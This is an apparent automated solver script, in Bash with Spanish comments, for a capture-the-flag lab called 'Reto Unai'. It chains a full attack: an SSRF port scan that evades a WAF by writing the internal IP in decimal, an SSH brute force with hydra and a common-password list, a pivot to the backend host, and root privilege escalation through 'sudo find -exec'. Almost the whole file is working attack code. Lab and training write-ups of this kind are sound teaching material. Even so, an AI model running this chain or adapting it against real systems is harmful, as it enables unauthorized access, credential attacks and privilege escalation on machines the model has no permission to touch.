#!/bin/bash
# Script de solución automatizada para el Reto Unai

PORT_EXT=${1:-2222}
IP_BACKEND_DECIMAL="170526484" # 10.42.7.20 en formato decimal

echo "[*] 1. Obteniendo Flag de Usuario 1 (Bypass Local)..."
sshpass -p 'user1' ssh -o StrictHostKeyChecking=no -p $PORT_EXT user1@127.0.0.1 \
    "curl -s http://127.0.0.1/" | grep -oP 'unai\{.*?\}'

echo "[*] 2. Escaneando puertos en el Backend vía SSRF (Bypass WAF)..."
# Escaneamos un rango de puertos (ej. 8880-8890) para encontrar el 8888
TARGET_PORT=""
for port in {8880..8890}; do
    RESPONSE=$(sshpass -p 'user1' ssh -p $PORT_EXT user1@127.0.0.1 \
        "curl -s 'http://127.0.0.1/?url=http://$IP_BACKEND_DECIMAL:$port'")
    if [[ "$RESPONSE" == *"SSH interno activo"* ]]; then
        echo "[+] Puerto encontrado: $port"
        echo "[+] Diccionario obtenido: $RESPONSE"
        TARGET_PORT=$port
        break
    fi
done

echo "[*] 3. Ejecutando Fuerza Bruta SSH contra el Backend..."
# Usamos hydra desde el Gateway (ya instalado en el prepare.sh)
# El diccionario se extrae del paso anterior: 123456, password, admin, superman123, qwerty
echo "123456\npassword\nadmin\nsuperman123\nqwerty" > pass.txt
scp -P $PORT_EXT pass.txt user1@127.0.0.1:/tmp/pass.txt > /dev/null
PASSWORD=$(sshpass -p 'user1' ssh -p $PORT_EXT user1@127.0.0.1 \
    "hydra -l admin -P /tmp/pass.txt 10.42.7.20 ssh" | grep "password:" | awk '{print $7}')
echo "[+] Password encontrado: $PASSWORD"

echo "[*] 4. Obteniendo Flag de Usuario 2 (Pivoting SSH)..."
sshpass -p 'user1' ssh -p $PORT_EXT user1@127.0.0.1 \
    "sshpass -p '$PASSWORD' ssh -o StrictHostKeyChecking=no admin@10.42.7.20 'cat flag_user2.txt'"

echo "[*] 5. Obteniendo Flag de Root (Escalada de privilegios con sudo find)..."
sshpass -p 'user1' ssh -p $PORT_EXT user1@127.0.0.1 \
    "sshpass -p '$PASSWORD' ssh -o StrictHostKeyChecking=no admin@10.42.7.20 'sudo find . -exec cat /root_flag/flag_root.txt \; -quit'"